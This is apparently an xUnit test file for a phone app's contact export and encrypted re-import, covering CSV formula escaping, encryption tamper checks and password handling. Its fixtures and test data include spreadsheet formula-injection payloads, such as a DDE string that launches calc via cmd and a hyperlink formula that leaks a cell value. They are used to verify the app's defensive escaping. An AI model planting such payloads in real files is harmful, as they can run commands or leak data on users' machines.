using System.Buffers.Binary;
using System.Text;
using System.Text.RegularExpressions;
using BlindPhone.App;
using BlindPhone.Contacts;
using BlindPhone.Core.Domain;
using Xunit;

namespace BlindPhone.Windows.Tests;

/// <summary>
/// Esportazione della rubrica in CSV e nella rubrica cifrata di BlindPhone, e ritorno.
/// </summary>
/// <remarks>
/// <para>
/// La promessa da tenere è una sola: <b>esportare e reimportare non cambia la
/// rubrica</b>, per i campi che l'importazione legge. Le prove la verificano dalle due
/// strade che un file esportato prende davvero — il CSV letto dal disco con il
/// riconoscimento delle colonne, la rubrica cifrata aperta in memoria con la
/// password — e con i valori che la mettono in pericolo: un numero internazionale,
/// un nominativo che Excel eseguirebbe come formula, una lettera accentata.
/// </para>
/// <para>
/// Le rubriche cifrate delle prove usano il minimo delle iterazioni accettate e non le
/// 600.000 vere, che costano mezzo secondo a derivazione: la lentezza è il punto della
/// cifratura, non delle prove. Una prova sola, quella dell'esportazione completa, usa
/// il valore vero.
/// </para>
/// </remarks>
public sealed class EsportazioneRubricaTests : IDisposable
{
    private const int IterazioniDiProva = EncryptedContactFile.MinimumIterations;

    private readonly string _cartella = Path.Combine(
        Path.GetTempPath(), "blindphone-esportazione-" + Guid.NewGuid().ToString("N"));

    public EsportazioneRubricaTests() => Directory.CreateDirectory(_cartella);

    public void Dispose()
    {
        try { Directory.Delete(_cartella, recursive: true); } catch (IOException) { }
    }

    // -----------------------------------------------------------------------
    // Voci di prova
    // -----------------------------------------------------------------------

    private static Contact Persona() => new()
    {
        Id = Guid.NewGuid(),
        FirstName = "Niccolò",
        LastName = "Bianchi",
        DisplayName = "Bianchi Niccolò",
        PhoneticName = "Nikkolò Biànki",
        Organization = "Azienda Ospedaliera",
        Department = "Radiologia",
        JobTitle = "Tecnico di radiologia",
        Category = "Medico di guardia",
        RelatedTo = "3300",
        Building = "Padiglione Barbieri",
        Floor = "Piano secondo",
        Email = "n.bianchi@example.org",
        Notes = "Reperibile il sabato",
        Numbers =
        [
            new PhoneNumber("2127", PhoneNumberKind.Extension, true),
            new PhoneNumber("+39 0521 703111", PhoneNumberKind.Work, false),
            new PhoneNumber("333 1234567", PhoneNumberKind.Mobile, false),
            new PhoneNumber("0521 999999", PhoneNumberKind.Fax, false),
        ],
        Kind = ContactKind.Person,
        IsFavorite = true,
        SpeedDialSlot = 3,
        IsVip = true,
        Source = "CSV: rubrica.csv",
    };

    /// <summary>Un nominativo scritto nella sorgente per farsi eseguire da Excel.</summary>
    private static Contact Trappola() => new()
    {
        Id = Guid.NewGuid(),
        DisplayName = "=COLLEG.IPERTESTUALE(\"https://example.org/?\"&A2;\"Apri\")",
        Category = "@SOMMA(1;2)",
        Department = "-2+3+cmd|' /C calc'!A0",
        Numbers = [new PhoneNumber("2200", PhoneNumberKind.Extension, true)],
        Kind = ContactKind.Service,
        Source = "Directory",
    };

    private static Contact NumeroBreve() => new()
    {
        Id = Guid.NewGuid(),
        DisplayName = "Guardia medica",
        Category = "Numero breve",
        Numbers = [new PhoneNumber("118", PhoneNumberKind.Extension, true)],
        Kind = ContactKind.ShortCode,
        Source = "CSV: rubrica.csv (numeri brevi)",
    };

    private static Contact[] Rubrica() => [Persona(), Trappola(), NumeroBreve()];

    // -----------------------------------------------------------------------
    // Il CSV
    // -----------------------------------------------------------------------

    [Fact]
    public void ITitoliDellEsportazioneSiAbbinanoDaSoli()
    {
        // Il file esportato da una postazione si importa su un'altra senza toccare
        // l'abbinamento: il riconoscimento deve dare esattamente quello del formato.
        Assert.Equal(ContactCsvExport.ReadMapping, CsvColumnMapping.Guess(ContactCsvExport.Headers));
    }

    [Fact]
    public void ITitoliNonSembranoLaRubricaDiUnGestionale()
    {
        // Un profilo riconosciuto sostituirebbe l'abbinamento con il suo.
        Assert.Null(ContactSourceProfile.Recognize(ContactCsvExport.Headers));
    }

    [Fact]
    public void IlFileSiApreInExcelGiaInColonne()
    {
        var file = ContactCsvExport.ToBytes(Rubrica());

        // BOM UTF-8: senza, Excel legge Windows-1252 e "Niccolò" diventa "NiccolÃ²".
        Assert.Equal(new byte[] { 0xEF, 0xBB, 0xBF }, file[..3]);

        var testo = Encoding.UTF8.GetString(file, 3, file.Length - 3);
        var righe = testo.Split("\r\n", StringSplitOptions.RemoveEmptyEntries);

        Assert.Equal(string.Join(';', ContactCsvExport.Headers), righe[0]);
        Assert.Equal(4, righe.Length);
    }

    [Fact]
    public void LeVociEsconoInOrdineAlfabetico()
    {
        var file = ContactCsvExport.ToBytes([NumeroBreve(), Persona()]);
        var righe = Encoding.UTF8.GetString(file).Split("\r\n", StringSplitOptions.RemoveEmptyEntries);

        Assert.StartsWith("Bianchi Niccolò;", righe[1]);
        Assert.StartsWith("Guardia medica;", righe[2]);
    }

    [Fact]
    public void ICampiDellaPostazioneNonEsconoDallaPostazione()
    {
        var testo = Encoding.UTF8.GetString(ContactCsvExport.ToBytes([Persona()]));

        Assert.DoesNotContain("Preferit", testo, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("VIP", testo, StringComparison.Ordinal);
        Assert.DoesNotContain("rapid", testo, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void GliAltriNumeriFinisconoInCodaSenzaRipetizioni()
    {
        var voce = Persona() with
        {
            Numbers =
            [
                new PhoneNumber("2127", PhoneNumberKind.Extension, true),
                new PhoneNumber("2128", PhoneNumberKind.Extension, false),
                new PhoneNumber("0521 999999", PhoneNumberKind.Fax, false),
                new PhoneNumber("2127", PhoneNumberKind.Other, false),
            ],
        };

        var campi = ContactCsvExport.Fields(voce);
        var colonna = (string name) => campi[ContactCsvExport.Headers.ToList().IndexOf(name)];

        Assert.Equal("2127", colonna("Interno"));
        Assert.Equal("2128 / 0521 999999", colonna("Altri numeri"));
        Assert.Equal("", colonna("Telefono") ?? "");
    }

    [Theory]
    [InlineData("=1+1", "'=1+1")]
    [InlineData("@SOMMA(1;2)", "'@SOMMA(1;2)")]
    [InlineData("+cmd|' /C calc'!A0", "'+cmd|' /C calc'!A0")]
    [InlineData("-2+3+cmd|' /C calc'!A0", "'-2+3+cmd|' /C calc'!A0")]
    [InlineData("\tnascosto", "'\tnascosto")]
    [InlineData("+39 0521 703111", "+39 0521 703111")]
    [InlineData("+39 (0521) 70.31.11", "+39 (0521) 70.31.11")]
    [InlineData("-", "-")]
    [InlineData("Radiologia", "Radiologia")]
    [InlineData("L'Aquila", "L'Aquila")]
    [InlineData("", "")]
    [InlineData(null, "")]
    public void LeFormuleRicevonoLApostrofoINumeriDiTelefonoNo(string? valore, string atteso)
    {
        Assert.Equal(atteso, ContactCsvExport.GuardFormula(valore));
    }

    [Theory]
    [InlineData("'=1+1", "=1+1")]
    [InlineData("'+39 0521", "+39 0521")]
    [InlineData("'Ospedale", "'Ospedale")]
    [InlineData("'", "'")]
    [InlineData("L'Aquila", "L'Aquila")]
    public void LImportazioneToglieSoltantoLApostrofoDiProtezione(string valore, string atteso)
    {
        Assert.Equal(atteso, ContactCsvExport.UnguardFormula(valore));
    }

    [Fact]
    public async Task IlCsvEsportatoSiReimportaDalDiscoUgualeAPrima()
    {
        var percorso = Path.Combine(_cartella, "rubrica.csv");
        ContactExport.WriteReplacing(percorso, ContactCsvExport.ToBytes(Rubrica()));

        // La strada di un CSV qualunque: titoli letti dal file, riconoscimento,
        // codifica e delimitatore rilevati.
        var mappatura = CsvColumnMapping.Guess(CsvContactSource.ReadHeaders(percorso));
        var sorgente = new CsvContactSource(percorso, mappatura);

        Assert.Equal("punto e virgola", sorgente.DelimiterDescription);

        var voci = await sorgente.LoadAsync(CancellationToken.None);

        AssertStesseVoci(Rubrica(), voci);
    }

    [Fact]
    public async Task UnApostrofoDiProtezioneScrittoAManoSiToglieAllImportazione()
    {
        var percorso = Path.Combine(_cartella, "a-mano.csv");
        await File.WriteAllTextAsync(percorso, "Nominativo;Interno\r\n'=SOMMA(1);'+39 0521 703111\r\n", new UTF8Encoding(true));

        var sorgente = new CsvContactSource(percorso, CsvColumnMapping.Guess(CsvContactSource.ReadHeaders(percorso)));
        var voce = Assert.Single(await sorgente.LoadAsync(CancellationToken.None));

        Assert.Equal("=SOMMA(1)", voce.DisplayName);
        Assert.Equal("+39 0521 703111", voce.PrimaryNumber);
    }

    // -----------------------------------------------------------------------
    // La rubrica cifrata
    // -----------------------------------------------------------------------

    [Fact]
    public void LaRubricaCifrataSiApreConLaSuaPassword()
    {
        var chiaro = ContactCsvExport.ToBytes(Rubrica());
        var cifrato = EncryptedContactFile.Encrypt(chiaro, "una password lunga", IterazioniDiProva);

        Assert.True(EncryptedContactFile.HasSignature(cifrato));
        Assert.Equal(chiaro, EncryptedContactFile.Decrypt(cifrato, "una password lunga"));
    }

    [Fact]
    public void NelFileCifratoNonSiLeggeNiente()
    {
        var cifrato = EncryptedContactFile.Encrypt(ContactCsvExport.ToBytes(Rubrica()), "una password lunga", IterazioniDiProva);
        var comeTesto = Encoding.UTF8.GetString(cifrato);

        Assert.StartsWith("BlindPhone: rubrica cifrata.", comeTesto);
        Assert.DoesNotContain("Bianchi", comeTesto);
        Assert.DoesNotContain("Nominativo", comeTesto);
        Assert.DoesNotContain("2127", comeTesto);
    }

    [Fact]
    public void DueEsportazioniDellaStessaRubricaNonSiSomigliano()
    {
        var chiaro = ContactCsvExport.ToBytes(Rubrica());

        var prima = EncryptedContactFile.Encrypt(chiaro, "una password lunga", IterazioniDiProva);
        var seconda = EncryptedContactFile.Encrypt(chiaro, "una password lunga", IterazioniDiProva);

        // Sale e nonce nuovi a ogni esportazione: due file uguali direbbero che la
        // rubrica non e' cambiata, ed e' gia' un'informazione.
        Assert.NotEqual(prima, seconda);
    }

    [Fact]
    public void LaPasswordSbagliataNonApreIlFile()
    {
        var cifrato = EncryptedContactFile.Encrypt(ContactCsvExport.ToBytes(Rubrica()), "una password lunga", IterazioniDiProva);

        Assert.Null(EncryptedContactFile.Decrypt(cifrato, "un'altra password"));
    }

    [Fact]
    public void UnaPasswordSceltaSiRispettaLetteraPerLettera()
    {
        var cifrato = EncryptedContactFile.Encrypt([1, 2, 3], "Rubrica-Ospedale-2026", IterazioniDiProva);

        // Le tolleranze valgono per la forma delle password generate, non per tutte.
        Assert.Null(EncryptedContactFile.Decrypt(cifrato, "rubrica-ospedale-2026"));
        Assert.NotNull(EncryptedContactFile.Decrypt(cifrato, "  Rubrica-Ospedale-2026 "));
    }

    [Fact]
    public void LaPasswordGenerataSiAccettaDettataSenzaTrattiniEConLeMaiuscole()
    {
        var password = ContactFilePassword.Generate();
        var cifrato = EncryptedContactFile.Encrypt([1, 2, 3], password, IterazioniDiProva);

        var dettata = password.ToUpperInvariant().Replace('-', ' ');

        Assert.Equal(new byte[] { 1, 2, 3 }, EncryptedContactFile.Decrypt(cifrato, dettata));
    }

    [Fact]
    public void LaStessaLetteraAccentataScrittaInDueModiApreLoStessoFile()
    {
        var composta = "Città di Parma 2026";
        var scomposta = composta.Normalize(NormalizationForm.FormD);

        Assert.NotEqual(composta, scomposta);

        var cifrato = EncryptedContactFile.Encrypt([7], composta, IterazioniDiProva);

        Assert.Equal(new byte[] { 7 }, EncryptedContactFile.Decrypt(cifrato, scomposta));
    }

    [Fact]
    public void UnByteCambiatoNelContenutoNonApreIlFile()
    {
        var cifrato = EncryptedContactFile.Encrypt(ContactCsvExport.ToBytes(Rubrica()), "una password lunga", IterazioniDiProva);
        cifrato[^40] ^= 0x01;

        Assert.Null(EncryptedContactFile.Decrypt(cifrato, "una password lunga"));
    }

    [Fact]
    public void AbbassareLeIterazioniScritteNelFileNonServe()
    {
        var cifrato = EncryptedContactFile.Encrypt([1, 2, 3], "una password lunga", IterazioniDiProva * 2);

        // L'intestazione e' autenticata: chi abbassa le iterazioni per rendere piu'
        // rapido un attacco ottiene un file che non si apre piu'.
        var iterazioni = PosizioneIterazioni();
        BinaryPrimitives.WriteInt32LittleEndian(cifrato.AsSpan(iterazioni, 4), IterazioniDiProva);

        Assert.Null(EncryptedContactFile.Decrypt(cifrato, "una password lunga"));
    }

    [Fact]
    public void IterazioniFuoriMisuraSiDiconoDannoPrimaDellaPassword()
    {
        var cifrato = EncryptedContactFile.Encrypt([1, 2, 3], "una password lunga", IterazioniDiProva);
        BinaryPrimitives.WriteInt32LittleEndian(cifrato.AsSpan(PosizioneIterazioni(), 4), int.MaxValue);

        var errore = Assert.Throws<EncryptedContactFileException>(() => EncryptedContactFile.Inspect(cifrato));
        Assert.Equal(EncryptedContactFileProblem.Damaged, errore.Problem);
    }

    [Fact]
    public void UnFileTroncatoSiDiceDanneggiatoPrimaDellaPassword()
    {
        var cifrato = EncryptedContactFile.Encrypt([1, 2, 3], "una password lunga", IterazioniDiProva);

        foreach (var lunghezza in new[] { PosizioneIterazioni() - 1, PosizioneIterazioni() + 10, cifrato.Length - 17 })
        {
            var troncato = cifrato[..lunghezza];

            var errore = Assert.Throws<EncryptedContactFileException>(() => EncryptedContactFile.Inspect(troncato));
            Assert.Equal(EncryptedContactFileProblem.Damaged, errore.Problem);
        }
    }

    [Fact]
    public void UnFileDiUnaVersionePiuRecenteLoDice()
    {
        // La 2 e' quella con l'elenco dei colleghi (ColleghiNellaRubricaCifrataTests):
        // la prima che questa versione di BlindPhone non conosce e' la 3.
        var cifrato = EncryptedContactFile.Encrypt([1, 2, 3], "una password lunga", IterazioniDiProva);
        cifrato[PosizioneIterazioni() - 2] = 3;

        var errore = Assert.Throws<EncryptedContactFileException>(() => EncryptedContactFile.Inspect(cifrato));

        Assert.Equal(EncryptedContactFileProblem.NewerVersion, errore.Problem);
        Assert.Contains("aggiorna BlindPhone", errore.Message);
    }

    [Fact]
    public void UnCsvNonEUnaRubricaCifrata()
    {
        var csv = ContactCsvExport.ToBytes(Rubrica());

        Assert.False(EncryptedContactFile.HasSignature(csv));

        var errore = Assert.Throws<EncryptedContactFileException>(() => EncryptedContactFile.Inspect(csv));
        Assert.Equal(EncryptedContactFileProblem.NotEncryptedContacts, errore.Problem);
    }

    [Fact]
    public void LaFirmaSiRiconosceDalContenutoENonDalNome()
    {
        var rinominato = Path.Combine(_cartella, "rubrica.txt");
        File.WriteAllBytes(rinominato, EncryptedContactFile.Encrypt([1], "una password lunga", IterazioniDiProva));

        var csvTravestito = Path.Combine(_cartella, "rubrica" + EncryptedContactFile.Extension);
        File.WriteAllBytes(csvTravestito, ContactCsvExport.ToBytes(Rubrica()));

        Assert.True(EncryptedContactFile.HasSignature(rinominato));
        Assert.False(EncryptedContactFile.HasSignature(csvTravestito));
        Assert.False(EncryptedContactFile.HasSignature(Path.Combine(_cartella, "non-esiste")));
    }

    [Fact]
    public void IlGuastoDellaRubricaCifrataSiDiceComeTale()
    {
        var errore = new EncryptedContactFileException(EncryptedContactFileProblem.Damaged);

        Assert.Equal(errore.Message, ContactFileErrors.Describe(errore));
    }

    // -----------------------------------------------------------------------
    // La password
    // -----------------------------------------------------------------------

    [Fact]
    public void LaPasswordGenerataSiDettaAGruppiSenzaCaratteriAmbigui()
    {
        var forma = new Regex("^[a-z2-9]{4}(-[a-z2-9]{4}){3}$");

        var generate = Enumerable.Range(0, 200).Select(_ => ContactFilePassword.Generate()).ToList();

        Assert.All(generate, p =>
        {
            Assert.Matches(forma, p);
            Assert.DoesNotContain(p, c => c is '0' or '1' or 'o' or 'i' or 'l');
            Assert.True(ContactFilePassword.IsLongEnough(p));
        });

        Assert.Equal(generate.Count, generate.Distinct().Count());
    }

    [Fact]
    public void LeFormeDellaPasswordSonoPocheESenzaRipetizioni()
    {
        Assert.Equal(new[] { "k7qm-4rtx-9pzd-h2wc" }, ContactFilePassword.Candidates("k7qm-4rtx-9pzd-h2wc"));

        Assert.Equal(
            new[] { " K7QM 4RTX 9PZD H2WC ", "K7QM 4RTX 9PZD H2WC", "k7qm-4rtx-9pzd-h2wc" },
            ContactFilePassword.Candidates(" K7QM 4RTX 9PZD H2WC "));

        // Con un carattere che una password generata non ha, la forma generata non
        // si inventa.
        Assert.Equal(new[] { "k7qm-4rtx-9pzd-h2w0" }, ContactFilePassword.Candidates("k7qm-4rtx-9pzd-h2w0"));
    }

    [Fact]
    public void UnaPasswordCortaNonBasta()
    {
        Assert.False(ContactFilePassword.IsLongEnough("corta12"));
        Assert.True(ContactFilePassword.IsLongEnough("dodici-carat"));
    }

    [Fact]
    public void LaPasswordSiCompitaPerLaVoce()
    {
        Assert.Equal("k 7 q m, 4 r t x", ExportContactsWindow.Spelled("k7qm-4rtx"));
    }

    // -----------------------------------------------------------------------
    // Dall'archivio al file, e ritorno
    // -----------------------------------------------------------------------

    [Fact]
    public async Task LEsportazioneCifrataSiReimportaUgualeAPrima()
    {
        var archivio = new RubricaInMemoria(Rubrica());
        var percorso = Path.Combine(_cartella, "rubrica" + EncryptedContactFile.Extension);

        // Con le iterazioni vere: e' la strada del pulsante.
        var esito = await ContactExport.ExportAsync(archivio, percorso, "una password lunga", CancellationToken.None);

        Assert.Equal(new ContactExportResult(3, Encrypted: true), esito);
        Assert.True(EncryptedContactFile.HasSignature(percorso));

        var contenuto = EncryptedContactFile.Read(percorso);
        EncryptedContactFile.Inspect(contenuto);

        var csv = EncryptedContactFile.Decrypt(contenuto, "una password lunga");
        Assert.NotNull(csv);

        var sorgente = ContactExport.EncryptedSource(csv, percorso);
        var voci = await sorgente.LoadAsync(CancellationToken.None);

        Assert.Equal("Rubrica cifrata: rubrica.bprubrica", sorgente.Name);
        AssertStesseVoci(Rubrica(), voci);

        Assert.Contains(voci, v => v.Source == "Rubrica cifrata: rubrica.bprubrica");
        Assert.Contains(voci, v => v.Source == "Rubrica cifrata: rubrica.bprubrica (numeri brevi)");
    }

    [Fact]
    public async Task LEsportazioneInChiaroScriveIlCsv()
    {
        var archivio = new RubricaInMemoria(Rubrica());
        var percorso = Path.Combine(_cartella, "rubrica.csv");

        var esito = await ContactExport.ExportAsync(archivio, percorso, password: null, CancellationToken.None);

        Assert.Equal(new ContactExportResult(3, Encrypted: false), esito);
        Assert.Equal(ContactCsvExport.ToBytes(Rubrica()), await File.ReadAllBytesAsync(percorso));
    }

    [Fact]
    public void IlFileEsistenteSiSostituisceSenzaLasciareTemporanei()
    {
        var percorso = Path.Combine(_cartella, "rubrica.csv");
        File.WriteAllText(percorso, "vecchio contenuto molto piu' lungo di quello nuovo");

        ContactExport.WriteReplacing(percorso, [1, 2, 3]);

        Assert.Equal(new byte[] { 1, 2, 3 }, File.ReadAllBytes(percorso));
        Assert.Equal(new[] { "rubrica.csv" }, NomiDeiFile());
    }

    [Fact]
    public void UnaScritturaNonRiuscitaLasciaIlFileDiPrimaENessunTemporaneo()
    {
        var percorso = Path.Combine(_cartella, "rubrica.csv");
        File.WriteAllText(percorso, "contenuto di prima");

        // Il file tenuto aperto senza condivisione fa fallire la sostituzione.
        using (new FileStream(percorso, FileMode.Open, FileAccess.Read, FileShare.None))
        {
            var errore = Assert.ThrowsAny<IOException>(() => ContactExport.WriteReplacing(percorso, [1, 2, 3]));
            Assert.Contains("aperto in un altro programma", ContactFileErrors.DescribeWrite(errore));
        }

        Assert.Equal("contenuto di prima", File.ReadAllText(percorso));
        Assert.Equal(new[] { "rubrica.csv" }, NomiDeiFile());
    }

    [Fact]
    public void UnaCartellaDiReteFaAvvisarePrimaDelFileInChiaro()
    {
        Assert.NotNull(SettingsWindow.SharedFolderWarning(@"\\server\condivisa\rubrica.csv"));
        Assert.Null(SettingsWindow.SharedFolderWarning(Path.Combine(_cartella, "rubrica.csv")));
    }

    // -----------------------------------------------------------------------
    // Ausiliari
    // -----------------------------------------------------------------------

    /// <summary>I nomi dei file nella cartella della prova.</summary>
    private string[] NomiDeiFile() => [.. Directory.GetFiles(_cartella).Select(f => Path.GetFileName(f))];

    /// <summary>Posizione delle iterazioni nell'intestazione: firma, versione, derivazione.</summary>
    private static int PosizioneIterazioni()
    {
        var cifrato = EncryptedContactFile.Encrypt([0], "una password lunga", IterazioniDiProva);
        var firma = Encoding.ASCII.GetBytes("BlindPhone: rubrica cifrata. Si apre importandola in BlindPhone, con la password.\r\n");

        Assert.True(cifrato.AsSpan().StartsWith(firma));
        Assert.Equal(IterazioniDiProva, BinaryPrimitives.ReadInt32LittleEndian(cifrato.AsSpan(firma.Length + 2, 4)));

        return firma.Length + 2;
    }

    /// <summary>I campi che l'importazione rilegge sono uguali, voce per voce.</summary>
    private static void AssertStesseVoci(IReadOnlyList<Contact> attese, IReadOnlyList<Contact> lette)
    {
        Assert.Equal(attese.Count, lette.Count);

        foreach (var attesa in attese)
        {
            var letta = Assert.Single(lette, v => v.DisplayName == attesa.DisplayName);

            Assert.Equal(attesa.FirstName, letta.FirstName);
            Assert.Equal(attesa.LastName, letta.LastName);
            Assert.Equal(attesa.PhoneticName, letta.PhoneticName);
            Assert.Equal(attesa.Organization, letta.Organization);
            Assert.Equal(attesa.Department, letta.Department);
            Assert.Equal(attesa.JobTitle, letta.JobTitle);
            Assert.Equal(attesa.Category, letta.Category);
            Assert.Equal(attesa.RelatedTo, letta.RelatedTo);
            Assert.Equal(attesa.Building, letta.Building);
            Assert.Equal(attesa.Floor, letta.Floor);
            Assert.Equal(attesa.Email, letta.Email);
            Assert.Equal(attesa.Kind == ContactKind.ShortCode, letta.Kind == ContactKind.ShortCode);

            // I tre recapiti che l'importazione legge tornano con il loro tipo; gli
            // altri restano nella colonna «Altri numeri», che non si reimporta.
            foreach (var tipo in new[] { PhoneNumberKind.Extension, PhoneNumberKind.Work, PhoneNumberKind.Mobile })
            {
                Assert.Equal(
                    attesa.Numbers.FirstOrDefault(n => n.Kind == tipo)?.Number,
                    letta.Numbers.FirstOrDefault(n => n.Kind == tipo)?.Number);
            }
        }
    }

    /// <summary>Un archivio che restituisce le voci date, per l'esportazione.</summary>
    private sealed class RubricaInMemoria(IReadOnlyList<Contact> voci) : BlindPhone.Core.Abstractions.IContactRepository
    {
        public Task<IReadOnlyList<Contact>> GetAllAsync(CancellationToken cancellationToken) => Task.FromResult(voci);

        public Task<int> CountAsync(CancellationToken cancellationToken) => Task.FromResult(voci.Count);

        public Task<IReadOnlyList<Contact>> SearchAsync(string query, int limit, CancellationToken cancellationToken)
            => throw new NotSupportedException();

        public Task<IReadOnlyList<Contact>> ResolveByNumberAsync(string number, CancellationToken cancellationToken)
            => throw new NotSupportedException();

        public Task<Contact?> GetBySpeedDialAsync(int slot, CancellationToken cancellationToken)
            => throw new NotSupportedException();

        public Task<int> UpsertAsync(IEnumerable<Contact> contacts, string sourceName, CancellationToken cancellationToken)
            => throw new NotSupportedException();

        public Task<int> ClearAsync(string? sourceName, CancellationToken cancellationToken)
            => throw new NotSupportedException();
    }
}
